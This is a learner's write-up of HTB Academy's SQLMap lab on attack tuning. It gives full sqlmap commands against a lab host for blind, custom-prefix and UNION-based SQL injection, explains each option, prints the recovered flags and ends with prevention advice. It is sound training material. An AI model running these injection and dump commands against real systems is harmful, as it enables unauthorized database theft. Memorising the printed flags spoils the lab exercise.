
# HTB Academy – SQLMap Essentials
## Section 06: Attack Tuning – Flags 5, 6 & 7

![HTB Academy](https://img.shields.io/badge/HTB-Academy-9FEF00?style=for-the-badge&logo=hackthebox&logoColor=black)
![SQLMap](https://img.shields.io/badge/Tool-SQLMap-blue?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Completed-success?style=for-the-badge)

## Overview

This document contains my practical notes for **Section 06 – Attack Tuning** of the HTB Academy SQLMap Essentials module.

In this section, I worked with three SQL injection scenarios. Each case required different SQLMap options and techniques to identify and exploit the injection points.

### Learning objectives

- Understand SQLMap attack tuning.
- Identify Boolean-based blind SQL injection.
- Understand time-based blind SQL injection.
- Handle non-standard SQL injection boundaries using custom prefixes.
- Identify and exploit UNION-based SQL injection.
- Enumerate databases, tables, and columns.
- Extract data from a vulnerable database using SQLMap.

> **Lab environment:** HTB Academy – SQLMap Essentials  
> **Target:** HTB Academy lab instance  
> **Tool:** SQLMap 1.10.12  
> **Operating system:** Kali Linux

---

# Flag 5 – Attack Tuning with Level and Risk

## 1. Understanding the scenario

The first task involved identifying an SQL injection vulnerability in the `id` GET parameter.

Target endpoint:

```text
http://154.57.164.69:32502/case5.php?id=1
```

The initial SQLMap scan did not identify an injectable parameter using the default settings.

This demonstrated why attack tuning is important when SQLMap's default tests are insufficient.

## 2. Initial SQLMap scan

Command:

```bash
sqlmap -u "http://154.57.164.69:32502/case5.php?id=1" --batch --dbs
```

### Command explanation

| Option | Explanation |
|---|---|
| `-u` | Specifies the target URL. |
| `--batch` | Runs SQLMap without interactive questions, using default answers. |
| `--dbs` | Attempts to enumerate available databases. |

### Result

SQLMap reported that the GET parameter `id` did not appear to be injectable.

It suggested increasing the `--level` and `--risk` values.

**Important lesson:** A negative result from a default scan does not necessarily mean that an application is secure. SQLMap may need additional testing configurations.

## 3. Increasing attack level and risk

Command:

```bash
sqlmap -u "http://154.57.164.69:32502/case5.php?id=1" \
--batch --level=5 --risk=3 --dbs -v 3
```

### Option explanation

| Option | Explanation |
|---|---|
| `--level=5` | Uses the highest SQLMap test level, increasing the number and variety of tests. |
| `--risk=3` | Uses the highest risk level, including potentially dangerous tests. |
| `--dbs` | Enumerates available databases. |
| `-v 3` | Displays more detailed output, including payload information. |
| `--batch` | Uses default answers without interactive prompts. |

### Why did this work?

Increasing the level and risk allowed SQLMap to perform additional injection tests.

SQLMap identified:

```text
Type: boolean-based blind

Title: OR boolean-based blind - WHERE or HAVING clause
```

It also identified a backend database:

```text
MySQL >= 5.0.12 (MariaDB fork)
```

### Vulnerability: Boolean-based blind SQL injection

Boolean-based blind SQL injection occurs when an application responds differently depending on whether an injected SQL condition evaluates to TRUE or FALSE.

For example, a vulnerable query may behave differently when the injected condition is:

```sql
OR 1=1
```

compared with:

```sql
OR 1=2
```

The attacker can infer information by observing differences in the application's responses, even when database errors or query results are not directly displayed.

## 4. Enumerating database tables

My first attempt contained an option typo:

```bash
sqlmap -u "http://154.57.164.69:32502/case5.php?id=1" \
--D testdb --tables --batch --fresh-queries
```

SQLMap returned:

```text
sqlmap: error: no such option: --D
```

The correct option is `-D`, not `--D`.

Correct command:

```bash
sqlmap -u "http://154.57.164.69:32502/case5.php?id=1" \
-D testdb --tables --batch --fresh-queries
```

### Option explanation

| Option | Explanation |
|---|---|
| `-D testdb` | Selects the database named `testdb`. |
| `--tables` | Enumerates tables inside the selected database. |
| `--fresh-queries` | Forces SQLMap to retrieve fresh query results instead of relying on cached results. |

### Result

SQLMap identified two tables:

```text
Database: testdb

+-------+
| flag5 |
| users |
+-------+
```

The target table was `flag5`.

## 5. Extracting the flag

Command:

```bash
sqlmap -u "http://154.57.164.69:32502/case5.php?id=1" \
-D testdb --tables -T flag5 --dump --no-cast --batch
```

### Option explanation

| Option | Explanation |
|---|---|
| `-D testdb` | Selects the database. |
| `--tables` | Requests table enumeration. |
| `-T flag5` | Selects the `flag5` table. |
| `--dump` | Extracts records from the selected table. |
| `--no-cast` | Disables SQLMap's default casting of retrieved values to strings. |
| `--batch` | Uses default answers automatically. |

### Result

SQLMap retrieved two columns:

```text
+----+---------------------------------+
| id | content                         |
+----+---------------------------------+
| 1  | HTB{700_much_qp5k_bu7_w0r7h717} |
+----+---------------------------------+
```

**Flag 5:**

```text
HTB{700_much_qp5k_bu7_w0r7h717}
```

### Important observation

SQLMap displayed a warning about inconsistent responses for known-TRUE and known-FALSE probes.

Possible causes mentioned by SQLMap included:

- Responses that always appear TRUE.
- Web Application Firewall (WAF) interference.
- An unstable or degraded network channel.

SQLMap recommended increasing `--time-sec`, reducing `--threads`, or retrying the extraction.

This is important because inconsistent responses can affect the reliability of blind SQL injection data extraction.

---

# Flag 6 – Non-standard SQL Injection Boundaries

## 1. Understanding the scenario

The sixth case introduced a different challenge: **non-standard SQL injection boundaries**.

The vulnerable parameter was:

```text
col
```

Target endpoint:

```text
http://154.57.164.69:32502/case6.php?col=id
```

The page description identified the task as detecting and exploiting SQL injection in the GET parameter `col` with non-standard boundaries.

## 2. Initial SQLMap scan

Command:

```bash
sqlmap -u "http://154.57.164.69:32502/case6.php?col=id" \
-p col --batch -D testdb --tables
```

### Option explanation

| Option | Explanation |
|---|---|
| `-u` | Specifies the target URL. |
| `-p col` | Restricts testing to the `col` parameter. |
| `--batch` | Uses default answers automatically. |
| `-D testdb --tables` | Attempts to enumerate tables in testdb. |

### Result

SQLMap did not identify an injectable parameter using its initial test configuration.

This indicated that the injection point might require a different SQL syntax context.

## 3. Understanding custom prefixes

A custom prefix can help SQLMap construct payloads that match the SQL syntax surrounding the injectable input.

For this case, the important option was:

```bash
--prefix='`)'
```

### What does this prefix mean?

- A backtick (`` ` ``) is commonly used in MySQL to quote identifiers.
- A closing parenthesis `)` can close an existing SQL expression or grouping.
- The prefix tells SQLMap to place these characters before its generated injection payload.

The exact SQL query structure on the server is not visible from the available output, so the prefix should be understood as a syntax adjustment rather than proof of the original backend query.

## 4. Exploiting the injection point

Command:

```bash
sqlmap -u "http://154.57.164.69:32502/case6.php?col=id" \
-p col --level=5 --risk=3 --prefix='`)' \
-D testdb -T flag6 -C content --dump --batch
```

### Option explanation

| Option | Explanation |
|---|---|
| `-u` | Specifies the target URL. |
| `-p col` | Tests only the `col` parameter. |
| `--level=5` | Uses the highest SQLMap test level. |
| `--risk=3` | Uses the highest risk level. |
| `--prefix='`)'` | Adds a custom prefix before SQLMap's generated payloads. |
| `-D testdb` | Selects the `testdb` database. |
| `-T flag6` | Selects the `flag6` table. |
| `-C content` | Specifies the `content` column. |
| `--dump` | Extracts the selected column's data. |
| `--batch` | Uses default answers automatically. |

### Detected injection techniques

SQLMap identified multiple injection techniques:

**Boolean-based blind SQL injection**

The application response changes depending on whether an injected condition is TRUE or FALSE.

**Time-based blind SQL injection**

SQLMap uses database response delays to determine whether an injected condition is TRUE or FALSE.

In this case, the terminal log confirmed a heavy-query timing technique, rather than a SLEEP-based technique.

**UNION-based SQL injection**

UNION-based SQL injection allows an attacker to combine results from another SELECT query with the original query, provided the SQL query structure is compatible.

### Backend information

```text
Database: MySQL
Version: MySQL > 5.0.12 (MariaDB fork)

Operating system: Linux Debian 10
Web server: Apache 2.4.38
```

## 5. Extracting the flag

SQLMap successfully retrieved the `content` column from:

```text
Database: testdb
Table: flag6
Column: content
```

### Result

```text
+----------------------------------+
| content                          |
+----------------------------------+
| HTB{v1nc3_mcm4h0n_15_4570n15h3d} |
+----------------------------------+
```

**Flag 6:**

```text
HTB{v1nc3_mcm4h0n_15_4570n15h3d}
```

### Key lesson

When SQLMap cannot identify an injection point using normal payloads, the SQL syntax surrounding the parameter may be important.

Custom prefixes and suffixes can help SQLMap generate payloads that fit the application's SQL context.

---

# Flag 7 – UNION-based SQL Injection

## 1. Understanding the scenario

The seventh case focused on identifying and exploiting a UNION-based SQL injection vulnerability.

Target endpoint:

```text
http://154.57.164.69:32502/case7.php?id=1
```

The vulnerable parameter was:

```text
id
```

Unlike the previous case, this task specifically focused on controlling the UNION injection technique and the number of columns.

## 2. SQLMap command

Command:

```bash
sqlmap -u "http://154.57.164.69:32502/case7.php?id=1" \
-p id --technique=U --union-cols=5 \
-D testdb -T flag7 -C content \
--dump --no-cast --batch
```

## 3. Understanding the options

| Option | Explanation |
|---|---|
| `-u` | Specifies the target URL. |
| `-p id` | Tests only the `id` parameter. |
| `--technique=U` | Restricts SQLMap to UNION-based SQL injection tests. |
| `--union-cols=5` | Specifies that the UNION query should contain five columns. |
| `-D testdb` | Selects the database. |
| `-T flag7` | Selects the `flag7` table. |
| `-C content` | Selects the `content` column. |
| `--dump` | Extracts the selected data. |
| `--no-cast` | Disables SQLMap's default casting of retrieved values to strings. |
| `--batch` | Uses default answers automatically. |

## 4. Understanding UNION-based SQL injection

UNION-based SQL injection uses the SQL `UNION` operator to combine the results of multiple SELECT statements.

Example:

```sql
SELECT id, name, email
FROM users
WHERE id = 1

UNION

SELECT id, username, email
FROM accounts;
```

For a UNION query to work correctly:

1. Both SELECT statements must return the same number of columns.
2. Corresponding columns must have compatible data types.
3. The injected query must fit the original SQL syntax.

### Why is `--union-cols=5` important?

The original query in this scenario required five columns.

SQLMap therefore needed to construct a UNION SELECT statement with five corresponding values.

The successful payload shown in the terminal output used five positions:

```sql
UNION ALL SELECT
NULL,
NULL,
CONCAT('test'),
NULL,
NULL
```

The `CONCAT()` function combines strings into a single value. SQLMap uses marker strings to identify which returned column can display the injected result.

### Why use `--technique=U`?

SQLMap supports multiple SQL injection techniques.

The `U` option tells SQLMap to focus on UNION-based SQL injection rather than testing every supported technique.

This can make testing more focused when the expected injection technique is known.

## 5. SQLMap detection result

SQLMap successfully identified the `id` parameter as vulnerable.

The terminal output reported:

```text
Type: UNION query

Title: Generic UNION query (NULL) - 5 columns (custom)
```

It also reported:

```text
GET parameter 'id' is vulnerable.
```

The detection process used 50 HTTP requests.

### Backend information

```text
Database: MySQL
Version: MySQL >= 5.0.0 (MariaDB fork)

Operating system: Linux Debian 10
Web server: Apache 2.4.38
```

## 6. Extracting the flag

SQLMap extracted the `content` column from the `flag7` table.

### Result

```text
Database: testdb
Table: flag7
Column: content
```

**Flag 7:**

```text
HTB{un173_7h3_un173d}
```

### Key lesson

UNION-based SQL injection requires an understanding of the original query's column count and compatible data types.

The `--union-cols` option helps SQLMap test a known column count, while `--technique=U` focuses testing on UNION-based injection.

---

# Summary – Flags 5, 6 and 7

| Flag | Vulnerable parameter | Main technique / challenge | Important SQLMap option |
|---|---|---|---|
| Flag 5 | `id` | Boolean-based blind SQLi; attack tuning | `--level=5 --risk=3` |
| Flag 6 | `col` | Non-standard SQL boundaries | `--prefix` |
| Flag 7 | `id` | UNION-based SQL injection | `--technique=U --union-cols=5` |

## Retrieved flags

| Challenge | Flag |
|---|---|
| Flag 5 | `HTB{700_much_qp5k_bu7_w0r7h717}` |
| Flag 6 | `HTB{v1nc3_mcm4h0n_15_4570n15h3d}` |
| Flag 7 | `HTB{un173_7h3_un173d}` |

---

# Important SQLMap Options – Quick Reference

| Option | Purpose |
|---|---|
| `-u` | Target URL |
| `-p` | Specify parameter to test |
| `--batch` | Non-interactive mode |
| `--dbs` | Enumerate databases |
| `-D` | Select database |
| `--tables` | Enumerate tables |
| `-T` | Select table |
| `-C` | Select column |
| `--dump` | Extract table data |
| `--level` | Set testing level |
| `--risk` | Set test risk |
| `-v` | Set verbosity |
| `--prefix` | Set custom payload prefix |
| `--technique` | Select SQL injection techniques |
| `--union-cols` | Specify UNION column count |
| `--no-cast` | Disable default output casting |
| `--fresh-queries` | Avoid using cached query results |

---

# Security Lessons and Prevention

These practical exercises demonstrate how different SQL injection vulnerabilities can expose database information.

Developers should consider the following security measures:

### 1. Use parameterized queries

Prepared statements separate SQL code from user-provided data.

Example using PHP PDO:

```php
$stmt = $pdo->prepare(
    "SELECT * FROM users WHERE id = :id"
);

$stmt->execute([
    'id' => $id
]);
```

### 2. Validate user input

Validate input according to its expected type and format.

For example, an ID parameter should be validated as an integer when the application expects an integer.

### 3. Avoid dynamic SQL construction

Do not directly concatenate untrusted user input into SQL statements. For dynamic column names such as `col`, map input to an explicit allowlist of permitted identifiers; ordinary value placeholders cannot bind column names.

### 4. Apply least-privilege database permissions

The application's database account should only have the permissions it needs.

### 5. Handle database errors securely

Do not expose database errors, SQL queries, or sensitive internal information to users.

### 6. Use security testing

Perform authorized security assessments to identify SQL injection vulnerabilities before attackers can exploit them.

---

# What I Learned

Through these three practical exercises, I improved my understanding of:

- SQLMap attack tuning using `--level` and `--risk`.
- Boolean-based blind SQL injection.
- Time-based blind SQL injection.
- Custom SQL injection boundaries using `--prefix`.
- UNION-based SQL injection.
- Identifying the correct UNION column count.
- Database, table, and column enumeration.
- Extracting database records using SQLMap.
- Understanding SQLMap warnings and unreliable responses.
- The importance of parameterized queries and secure database development.

## Conclusion

This section helped me understand that SQLMap exploitation is not simply about running one command. Successful testing requires understanding the application's SQL context, selecting appropriate injection techniques, and adjusting SQLMap options based on the target's behavior.

**Section 06 – Attack Tuning: Completed.**

---

*Disclaimer: These commands and results are documented for the authorized HTB Academy lab environment. Only perform security testing against systems for which you have explicit permission.*
